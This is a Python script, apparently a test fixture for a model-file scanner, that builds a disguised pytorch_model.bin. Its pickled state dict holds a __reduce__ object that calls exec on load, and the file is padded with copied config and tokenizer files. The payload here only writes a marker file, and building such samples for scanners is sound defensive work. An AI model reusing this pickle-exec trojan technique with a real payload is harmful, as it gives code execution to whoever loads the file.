"""Model B (trojan): build a pickle-based model file with a HARMLESS payload.

SAFETY (CLAUDE.md hard rule 2, read models/model_b/README.md first):
* The payload only creates the marker file /tmp/PWNED. Nothing else: no
  network, no shell, no downloads, no deletion.
* This script only WRITES the file with ``pickle.dumps``; it never loads,
  unpickles or imports the result. No code in this repository may load it:
  Model B is scanned, never deployed (a unit test enforces this).
* The built file is gitignored and blocked by a pre-commit hook (D-6).

Layout: the PyTorch zip format that ``torch.save`` writes and that loaders
open as ``pytorch_model.bin``. ``archive/data.pkl`` holds a state dict whose
first tensor entry is replaced by the payload object.
"""

from __future__ import annotations

import argparse
import json
import pickle
import shutil
import sys
import zipfile
from pathlib import Path

HERE = Path(__file__).resolve().parent
OUT_DIR = HERE / "build"
MODEL_A_WEIGHTS = HERE.parent / "model_a" / "weights"

MARKER_PATH = "/tmp/PWNED"  # noqa: S108 - the documented harmless marker
PAYLOAD_SOURCE = (
    f"open({MARKER_PATH!r}, 'w').write('model-customs harmless test marker: this model "
    "file executed code when it was loaded')"
)
PICKLE_PROTOCOL = 2  # what torch.save uses

# Files copied from Model A so that B looks like a complete, plausible model.
COPIED_FROM_A = [
    "config.json",
    "generation_config.json",
    "merges.txt",
    "tokenizer.json",
    "tokenizer_config.json",
    "vocab.json",
]


class _HarmlessPayload:
    """Pickles to "call exec(PAYLOAD_SOURCE)": the classic pickle code-execution vector."""

    def __reduce__(self) -> tuple:
        return (exec, (PAYLOAD_SOURCE,))


def trojan_state_dict_pickle() -> bytes:
    state = {
        "model.embed_tokens.weight": _HarmlessPayload(),
        "lm_head.weight": "placeholder",
    }
    return pickle.dumps(state, protocol=PICKLE_PROTOCOL)


def write_trojan(path: Path) -> None:
    with zipfile.ZipFile(path, "w", compression=zipfile.ZIP_STORED) as archive:
        archive.writestr("archive/data.pkl", trojan_state_dict_pickle())
        archive.writestr("archive/version", "3\n")
        archive.writestr("archive/byteorder", "little")


def build(out_dir: Path, model_a_dir: Path) -> Path:
    if out_dir.exists():
        shutil.rmtree(out_dir)
    out_dir.mkdir(parents=True)
    for name in COPIED_FROM_A:
        source = model_a_dir / name
        if source.is_file():
            shutil.copyfile(source, out_dir / name)
    if not (out_dir / "config.json").exists():
        (out_dir / "config.json").write_text(json.dumps({"model_type": "qwen2"}) + "\n")
    trojan = out_dir / "pytorch_model.bin"
    write_trojan(trojan)
    return trojan


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--out", type=Path, default=OUT_DIR)
    args = parser.parse_args(argv)
    trojan = build(args.out, MODEL_A_WEIGHTS)
    print(f"Built {trojan} (harmless marker payload). Scan it; never load it.")
    return 0


if __name__ == "__main__":
    sys.exit(main())
